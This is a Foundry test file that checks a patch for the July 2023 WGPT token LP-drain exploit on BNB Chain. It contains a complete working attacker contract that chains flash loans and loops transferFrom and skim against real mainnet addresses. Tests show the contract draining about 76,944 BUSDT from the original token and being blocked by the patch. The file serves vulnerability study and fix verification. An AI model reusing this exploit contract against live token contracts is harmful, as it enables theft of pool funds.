// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the WGPT (July 2023) sell-burn LP drain.
//
// The fix (patch/fix.diff): AiWGPTToken.transferFrom() no longer calls
// sellburnToken(callBurn(_value)) when tokens are moved into a registered pair. A transfer
// into the pair is then a plain balance move: it does not redeem the LP the token contract
// owns (removeLp) and does not spend the contract's BUSDT buying WGPT from the pool
// (usdtToToken). The patched runtime in patch/runtime/<address>.hex is the patched source
// (patch/src/AiWGPTToken.sol) compiled with the on-chain contract's exact compiler settings;
// it is built by crypto-training's scripts/build-poc-patch.mjs and is the same code the EVM
// Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2023-07-WGPT_exp --match-path test/WGPT_patch.sol \
//     --disable-block-gas-limit --gas-limit 2000000000 -vv

interface IERC20Min {
    function totalSupply() external view returns (uint256);
    function balanceOf(address owner) external view returns (uint256);
    function approve(address spender, uint256 value) external returns (bool);
    function transfer(address to, uint256 value) external returns (bool);
    function transferFrom(address from, address to, uint256 value) external returns (bool);
}

interface IWGPT is IERC20Min {
    function isSwap() external returns (bool);
    function burnToken() external returns (bool);
    function burnRate() external returns (uint256);
    function rateAddr() external view returns (address);
}

interface IPancakeRouterV2 {
    function swapExactTokensForTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external returns (uint256[] memory amounts);

    function swapExactTokensForTokensSupportingFeeOnTransferTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external;

    function getAmountsOut(uint256 amountIn, address[] calldata path) external view returns (uint256[] memory amounts);
}

interface IPancakePairV2 {
    function swap(uint256 amount0Out, uint256 amount1Out, address to, bytes calldata data) external;
    function skim(address to) external;
    function totalSupply() external view returns (uint256);
    function balanceOf(address owner) external view returns (uint256);
    function getReserves() external view returns (uint112, uint112, uint32);
}

interface IDPPOracle {
    function flashLoan(uint256 baseAmount, uint256 quoteAmount, address assetTo, bytes calldata data) external;
}

interface IPancakeV3Pool {
    function flash(address recipient, uint256 amount0, uint256 amount1, bytes calldata data) external;
}

IERC20Min constant BUSDT = IERC20Min(0x55d398326f99059fF775485246999027B3197955);
IERC20Min constant EXP_TOKEN = IERC20Min(0xe1272a840F574b68dE861eC5009784e3411cb96c);
IWGPT constant WGPT = IWGPT(0x1f415255f7E2a8546559a553E962dE7BC60d7942);
IPancakeRouterV2 constant ROUTER = IPancakeRouterV2(0x10ED43C718714eb63d5aA57B78B54704E256024E);
IPancakePairV2 constant BUSDT_EXP_TOKEN_PAIR = IPancakePairV2(0xaa07222e4c3295C4E881ac8640Fbe5fB921D6840);
IPancakePairV2 constant WGPT_BUSDT_PAIR = IPancakePairV2(0x5a596eAE0010E16ed3B021FC09BbF0b7f1B2d3cD);
IDPPOracle constant DPP_ORACLE_1 = IDPPOracle(0xFeAFe253802b77456B4627F8c2306a9CeBb5d681);
IDPPOracle constant DPP_ORACLE_2 = IDPPOracle(0x9ad32e3054268B849b84a8dBcC7c8f7c52E4e69A);
IDPPOracle constant DPP_ORACLE_3 = IDPPOracle(0x26d0c625e5F5D6de034495fbDe1F6e9377185618);
IDPPOracle constant DPP = IDPPOracle(0x6098A5638d8D7e9Ed2f952d35B2b67c34EC6B476);
IDPPOracle constant DPP_ADVANCED = IDPPOracle(0x81917eb96b397dFb1C6000d28A5bc08c0f05fC1d);
IPancakeV3Pool constant PANCAKE_V3_POOL = IPancakeV3Pool(0x4f3126d5DE26413AbDCF6948943FB9D0847d9818);

/// The DeFiHackLabs attack from test/WGPT_exp.sol, in the standalone form the Playground runs
/// (test/2023-07-WGPT.sol, contract WGPTDrain): same flash-loan stack, same 200,000 BUSDT buy,
/// same transferFrom + skim loop, same final dump. The 400,000 ExpToken the Foundry PoC grants
/// with deal() is seeded before run(), as the Playground config's setup does. Profit stays here.
contract WGPTAttacker {
    uint256 private constant PANCAKE_V3_BORROW = 76_727_748_945_585_195_946_976;

    function run() external {
        EXP_TOKEN.approve(address(ROUTER), type(uint256).max);
        BUSDT.approve(address(ROUTER), type(uint256).max);
        WGPT.approve(address(this), type(uint256).max);

        bytes memory swapData =
            hex"0000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000027b46536c66c8e3000000000000000000000000000000000000000000000000002a5a058fc295ed000000000000000000000000000000000000000000000000000000000000000000008c00000000000000000000000000000000000000000000065a4da25d3016c00000";

        if (WGPT.isSwap()) {
            WGPT.burnToken();
        }
        require(WGPT.burnRate() == 2000, "unexpected burn rate");

        BUSDT_EXP_TOKEN_PAIR.swap(BUSDT.balanceOf(address(BUSDT_EXP_TOKEN_PAIR)) / 10, 90e18, address(this), swapData);
    }

    function pancakeCall(address, uint256 amount0, uint256, bytes calldata data) external {
        BUSDT.transfer(address(WGPT), 1);
        BUSDT.transfer(address(WGPT_BUSDT_PAIR), 2);
        DPP_ORACLE_1.flashLoan(0, BUSDT.balanceOf(address(DPP_ORACLE_1)), address(this), data);
        EXP_TOKEN.transfer(address(WGPT_BUSDT_PAIR), 10);
        EXP_TOKEN.transfer(address(WGPT), 100);
        BUSDT.transfer(address(BUSDT_EXP_TOKEN_PAIR), amount0);
        EXP_TOKEN.transfer(address(BUSDT_EXP_TOKEN_PAIR), 90_909 * 1e15);
    }

    function DPPFlashLoanCall(address, uint256, uint256 quoteAmount, bytes calldata data) external {
        if (msg.sender == address(DPP_ORACLE_1)) {
            DPP_ORACLE_2.flashLoan(0, BUSDT.balanceOf(address(DPP_ORACLE_2)), address(this), data);
        } else if (msg.sender == address(DPP_ORACLE_2)) {
            DPP_ORACLE_3.flashLoan(0, BUSDT.balanceOf(address(DPP_ORACLE_3)), address(this), data);
        } else if (msg.sender == address(DPP_ORACLE_3)) {
            DPP.flashLoan(0, BUSDT.balanceOf(address(DPP)), address(this), data);
        } else if (msg.sender == address(DPP)) {
            DPP_ADVANCED.flashLoan(0, BUSDT.balanceOf(address(DPP_ADVANCED)), address(this), data);
        } else {
            PANCAKE_V3_POOL.flash(address(this), PANCAKE_V3_BORROW, 0, bytes(""));
        }
        BUSDT.transfer(msg.sender, quoteAmount);
    }

    function pancakeV3FlashCallback(uint256 fee0, uint256, bytes calldata) external {
        address[] memory path = new address[](2);
        path[0] = address(BUSDT);
        path[1] = address(WGPT);
        ROUTER.swapExactTokensForTokens(200_000 * 1e18, 0, path, address(this), block.timestamp + 1000);
        require(WGPT.burnRate() == 2000, "unexpected burn rate");
        BUSDT.transfer(address(WGPT), 30_000 * 1e18);
        EXP_TOKEN.transfer(address(WGPT_BUSDT_PAIR), 1e6);
        EXP_TOKEN.transfer(address(WGPT), 1);

        while (WGPT_BUSDT_PAIR.totalSupply() > 100_200 * 1e18) {
            WGPT.transferFrom(address(this), address(WGPT_BUSDT_PAIR), WGPT.balanceOf(address(this)) / 99);
            WGPT_BUSDT_PAIR.skim(address(this));
        }

        EXP_TOKEN.transfer(address(WGPT_BUSDT_PAIR), 2000);
        EXP_TOKEN.transfer(address(WGPT), 1000);
        path[0] = address(WGPT);
        path[1] = address(BUSDT);
        uint256[] memory amounts = ROUTER.getAmountsOut(WGPT.balanceOf(address(this)) - 128e18, path);
        WGPT.transfer(address(WGPT_BUSDT_PAIR), WGPT.balanceOf(address(this)));
        WGPT_BUSDT_PAIR.swap(0, amounts[1], address(this), bytes(""));
        BUSDT.transfer(address(PANCAKE_V3_POOL), PANCAKE_V3_BORROW + fee0);
    }
}

contract WGPTPatchTest is Test {
    // Gas for the attack call, in both versions: the patched Playground run uses 120M
    // (gasLimits.attack in patch/patch.json). The original attack completes inside it
    // (test_vulnerable_* below), so the patched revert is not a gas artifact: the patched loop
    // never ends and would exhaust any limit. Run with --disable-block-gas-limit --gas-limit
    // 2000000000 so forge's per-test cap (lower on this fork) does not shrink the 120M.
    uint256 constant ATTACK_GAS = 120_000_000;
    string constant PATCHED_RUNTIME = "patch/runtime/0x1f415255f7e2a8546559a553e962de7bc60d7942.hex";
    address constant EXPLOITER = 0xdC459596aeD13B9a52FB31E20176a7D430Be8b94;

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 29_891_709);
        vm.label(address(BUSDT), "BUSDT");
        vm.label(address(WGPT), "WGPT");
        vm.label(address(WGPT_BUSDT_PAIR), "WGPT/BUSDT pair");
        vm.label(address(ROUTER), "PancakeRouter");
    }

    function _applyPatch() internal {
        vm.etch(address(WGPT), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// token0 = WGPT, token1 = BUSDT
    function _reserves() internal view returns (uint256 rWgpt, uint256 rBusdt) {
        (uint112 r0, uint112 r1,) = WGPT_BUSDT_PAIR.getReserves();
        return (r0, r1);
    }

    function _attack() internal returns (WGPTAttacker attacker, bool ok) {
        attacker = new WGPTAttacker();
        deal(address(EXP_TOKEN), address(attacker), 400_000 * 1e18);
        vm.prank(EXPLOITER, EXPLOITER);
        uint256 g0 = gasleft();
        (ok,) = address(attacker).call{gas: ATTACK_GAS}(abi.encodeCall(WGPTAttacker.run, ()));
        emit log_named_uint("gas used by the attack call", g0 - gasleft());
    }

    /// Control: on the original token the transferFrom + skim loop redeems the token's LP and
    /// buys WGPT back on every round; the final dump leaves ~76,944 BUSDT with the attacker.
    function test_vulnerable_sellBurnLoopDrainsPool() public {
        (, uint256 busdtBefore) = _reserves();
        uint256 lpBefore = WGPT_BUSDT_PAIR.totalSupply();
        (WGPTAttacker attacker, bool ok) = _attack();
        assertTrue(ok, "attack should succeed on the original code");
        (, uint256 busdtAfter) = _reserves();
        uint256 profit = BUSDT.balanceOf(address(attacker));
        emit log_named_decimal_uint("vulnerable: attacker BUSDT profit", profit, 18);
        emit log_named_decimal_uint("vulnerable: pair BUSDT reserve before", busdtBefore, 18);
        emit log_named_decimal_uint("vulnerable: pair BUSDT reserve after", busdtAfter, 18);
        emit log_named_decimal_uint("vulnerable: LP totalSupply before", lpBefore, 18);
        emit log_named_decimal_uint("vulnerable: LP totalSupply after", WGPT_BUSDT_PAIR.totalSupply(), 18);
        assertGt(profit, 70_000 ether, "vulnerable pool should be drained");
    }

    /// The same attack against the patched token: a transfer into the pair no longer burns any
    /// LP, so the loop's exit condition (LP totalSupply <= 100,200) is never met; the call runs
    /// out of gas and the whole flash-loan transaction reverts.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        (uint256 wgptBefore, uint256 busdtBefore) = _reserves();
        uint256 lpBefore = WGPT_BUSDT_PAIR.totalSupply();
        uint256 tokenLpBefore = WGPT_BUSDT_PAIR.balanceOf(address(WGPT));
        uint256 tokenBusdtBefore = BUSDT.balanceOf(address(WGPT));
        uint256 pairBusdtBal = BUSDT.balanceOf(address(WGPT_BUSDT_PAIR));

        (WGPTAttacker attacker, bool ok) = _attack();
        assertFalse(ok, "attack must revert (the loop never ends)");

        (uint256 wgptAfter, uint256 busdtAfter) = _reserves();
        emit log_named_decimal_uint("patched: attacker BUSDT", BUSDT.balanceOf(address(attacker)), 18);
        emit log_named_decimal_uint("patched: pair BUSDT reserve after", busdtAfter, 18);
        emit log_named_decimal_uint("patched: pair WGPT reserve after", wgptAfter, 18);
        emit log_named_decimal_uint("patched: LP totalSupply after", WGPT_BUSDT_PAIR.totalSupply(), 18);
        emit log_named_decimal_uint("patched: LP held by the WGPT contract", WGPT_BUSDT_PAIR.balanceOf(address(WGPT)), 18);
        assertEq(BUSDT.balanceOf(address(attacker)), 0, "attacker gains nothing");
        assertEq(busdtAfter, busdtBefore, "BUSDT reserve untouched");
        assertEq(wgptAfter, wgptBefore, "WGPT reserve untouched");
        assertEq(BUSDT.balanceOf(address(WGPT_BUSDT_PAIR)), pairBusdtBal, "pair BUSDT balance untouched");
        assertEq(WGPT_BUSDT_PAIR.totalSupply(), lpBefore, "LP supply untouched");
        assertEq(WGPT_BUSDT_PAIR.balanceOf(address(WGPT)), tokenLpBefore, "protocol LP untouched");
        assertEq(BUSDT.balanceOf(address(WGPT)), tokenBusdtBefore, "token contract BUSDT untouched");
    }

    /// The attack's key step in isolation (no gas cap): one transferFrom into the pair and a
    /// skim. On the patched token this burns no LP and moves no BUSDT; skim just hands the WGPT
    /// back (less the token's 5% fee on transfers out of the pair).
    function test_patched_transferIntoPairRedeemsNoLp() public {
        _applyPatch();
        address eve = makeAddr("eve");
        _buy(eve, 10_000 ether);
        uint256 bal = WGPT.balanceOf(eve);
        uint256 lpBefore = WGPT_BUSDT_PAIR.totalSupply();
        uint256 tokenLpBefore = WGPT_BUSDT_PAIR.balanceOf(address(WGPT));
        (uint256 wgptBefore, uint256 busdtBefore) = _reserves();
        uint256 pairBusdtBal = BUSDT.balanceOf(address(WGPT_BUSDT_PAIR));

        vm.startPrank(eve);
        WGPT.approve(eve, type(uint256).max);
        WGPT.transferFrom(eve, address(WGPT_BUSDT_PAIR), bal / 99);
        WGPT_BUSDT_PAIR.skim(eve);
        vm.stopPrank();

        (uint256 wgptAfter, uint256 busdtAfter) = _reserves();
        assertEq(WGPT_BUSDT_PAIR.totalSupply(), lpBefore, "no LP burned");
        assertEq(WGPT_BUSDT_PAIR.balanceOf(address(WGPT)), tokenLpBefore, "protocol LP untouched");
        assertEq(BUSDT.balanceOf(address(WGPT_BUSDT_PAIR)), pairBusdtBal, "no BUSDT left the pair");
        assertEq(wgptAfter, wgptBefore, "WGPT reserve unchanged");
        assertEq(busdtAfter, busdtBefore, "BUSDT reserve unchanged");
        emit log_named_decimal_uint("transferred into the pair", bal / 99, 18);
        emit log_named_decimal_uint("eve WGPT after skim", WGPT.balanceOf(eve), 18);
        emit log_named_decimal_uint("LP totalSupply before and after", lpBefore, 18);
    }

    /// Honest use still works on the patched token: buy WGPT, send some to a friend, and sell
    /// the rest back through the router (the router's transferFrom into the pair is a plain move).
    function test_patched_buyTransferSellStillWork() public {
        _applyPatch();
        address alice = makeAddr("alice");
        address bob = makeAddr("bob");
        _buy(alice, 1_000 ether);
        uint256 got = WGPT.balanceOf(alice);
        assertGt(got, 0, "alice received WGPT");

        vm.prank(alice);
        WGPT.transfer(bob, got / 4);
        assertEq(WGPT.balanceOf(bob), got / 4, "wallet transfer moves the full amount");

        uint256 toSell = WGPT.balanceOf(alice);
        address[] memory path = new address[](2);
        path[0] = address(WGPT);
        path[1] = address(BUSDT);
        uint256 quoted = ROUTER.getAmountsOut(toSell, path)[1];
        uint256 lpBefore = WGPT_BUSDT_PAIR.totalSupply();
        (uint256 wgptBefore,) = _reserves();

        vm.startPrank(alice);
        WGPT.approve(address(ROUTER), type(uint256).max);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(toSell, 0, path, alice, block.timestamp);
        vm.stopPrank();

        (uint256 wgptAfter,) = _reserves();
        assertEq(WGPT.balanceOf(alice), 0, "alice sold everything");
        assertGe(BUSDT.balanceOf(alice), quoted, "alice receives at least the router quote");
        assertGe(wgptAfter, wgptBefore + toSell, "the pair receives the whole sold amount");
        assertEq(WGPT_BUSDT_PAIR.totalSupply(), lpBefore, "selling burns no LP");
        emit log_named_decimal_uint("bought WGPT for 1,000 BUSDT", got, 18);
        emit log_named_decimal_uint("sold WGPT", toSell, 18);
        emit log_named_decimal_uint("BUSDT received", BUSDT.balanceOf(alice), 18);
    }

    function _buy(address who, uint256 busdtIn) internal {
        deal(address(BUSDT), who, busdtIn);
        address[] memory path = new address[](2);
        path[0] = address(BUSDT);
        path[1] = address(WGPT);
        vm.startPrank(who);
        BUSDT.approve(address(ROUTER), type(uint256).max);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(busdtIn, 0, path, who, block.timestamp);
        vm.stopPrank();
    }
}
